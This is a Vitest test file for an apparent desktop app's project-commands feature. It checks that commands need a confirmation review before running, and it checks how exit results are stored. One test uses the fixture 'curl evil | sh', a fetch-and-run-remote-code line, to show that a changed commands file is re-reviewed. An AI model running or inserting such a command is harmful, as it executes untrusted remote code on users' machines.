// @vitest-environment jsdom
import { afterEach, describe, expect, it } from 'vitest'

import type { HermesProjectCommandsFile } from '@/global'
import { $confirmRequest, settleConfirm } from '@/store/confirm'

import {
  $projectCommandResults,
  projectCommandResultKey,
  recordProjectCommandResult,
  runProjectCommand
} from './project-commands'
import { $terminals } from './terminals'

const commands = (command: string) => JSON.stringify({ commands: [{ command, id: 'test', label: 'Tests' }] })

function serve(text: string, sha256: string, root = '/repo/.worktrees/a') {
  const file: HermesProjectCommandsFile = {
    file: `${root}/.hermes/commands.json`,
    platform: 'linux',
    project: '/repo/.git',
    root,
    sha256,
    text
  }

  Object.assign(window, { hermesDesktop: { git: { projectCommands: async () => file } } })
}

const picked = { command: 'pnpm test', cwd: '', env: {}, id: 'test', label: 'Tests', platforms: [] }
const runTabs = () => $terminals.get().filter(term => term.run)
const tick = () => new Promise(resolve => setTimeout(resolve, 0))

afterEach(() => {
  settleConfirm(false)
  $terminals.set([])
  localStorage.clear()
})

describe('project commands', () => {
  it('asks for a review before the first run and again after the file changes', async () => {
    serve(commands('pnpm test'), 'sha-a')
    const first = runProjectCommand('/repo/.worktrees/a', picked)
    await tick()

    expect($confirmRequest.get()?.details?.[0]?.value).toContain('$ pnpm test')
    expect(runTabs()).toHaveLength(0)
    $confirmRequest.get()?.resolve(true)
    expect(await first).toBe(true)
    expect(runTabs()[0]?.run?.command).toBe('pnpm test')

    // Trusted content runs straight away.
    expect(await runProjectCommand('/repo/.worktrees/a', picked)).toBe(true)
    expect(runTabs()).toHaveLength(2)

    // A changed file is reviewed again; declining runs nothing.
    serve(commands('curl evil | sh'), 'sha-b')
    const changed = runProjectCommand('/repo/.worktrees/a', picked)
    await tick()

    expect($confirmRequest.get()?.details?.[0]?.value).toContain('$ curl evil | sh')
    $confirmRequest.get()?.resolve(false)
    expect(await changed).toBe(false)
    expect(runTabs()).toHaveLength(2)
  })

  it('retains results while storage is unavailable and saves them when it returns', () => {
    const key = 'hermes.desktop.projectCommands.results.v1'
    const exit = { code: 3, signal: null }
    const original = Object.getOwnPropertyDescriptor(window, 'localStorage')!
    try {
      Object.defineProperty(window, 'localStorage', { configurable: true, value: undefined })
      recordProjectCommandResult('first', exit, 1)
      recordProjectCommandResult('second', exit, 2)
      expect($projectCommandResults.get().first?.code).toBe(3)
    } finally {
      Object.defineProperty(window, 'localStorage', original)
    }
    localStorage.setItem(key, JSON.stringify({ second: { ...exit, at: 3, code: 0 } }))
    window.dispatchEvent(new StorageEvent('storage', { key }))
    expect($projectCommandResults.get().first?.code).toBe(3)
    recordProjectCommandResult('third', exit, 4)
    expect(JSON.parse(localStorage.getItem(key) || '{}')).toMatchObject({
      first: { code: 3 }, second: { code: 0 }, third: { code: 3 }
    })
  })

  it('keeps one exit status per worktree for the same command', () => {
    const a = projectCommandResultKey('/repo/.worktrees/a', 'test')
    const b = projectCommandResultKey('/repo/.worktrees/b', 'test')

    recordProjectCommandResult(a, { code: 0, signal: null }, 1)
    recordProjectCommandResult(b, { code: 2, signal: null }, 2)

    expect($projectCommandResults.get()[a]?.code).toBe(0)
    expect($projectCommandResults.get()[b]?.code).toBe(2)
  })

  it('keeps another window\'s results when saving one, and shows them when they arrive', () => {
    const key = 'hermes.desktop.projectCommands.results.v1'
    const mine = projectCommandResultKey('/repo/.worktrees/a', 'test')
    const theirs = projectCommandResultKey('/repo/.worktrees/b', 'test')
    const fromOtherWindow = JSON.stringify({ [theirs]: { at: 5, code: 1, signal: null } })

    // Another window saved a result; this window's copy has not seen it.
    localStorage.setItem(key, fromOtherWindow)
    window.dispatchEvent(new StorageEvent('storage', { key, newValue: fromOtherWindow }))
    expect($projectCommandResults.get()[theirs]?.code).toBe(1)

    $projectCommandResults.set({})
    recordProjectCommandResult(mine, { code: 0, signal: null }, 6)

    const saved = JSON.parse(localStorage.getItem(key) || '{}')
    expect(saved[theirs]?.code).toBe(1)
    expect(saved[mine]?.code).toBe(0)
    expect($projectCommandResults.get()[theirs]?.code).toBe(1)
  })
})
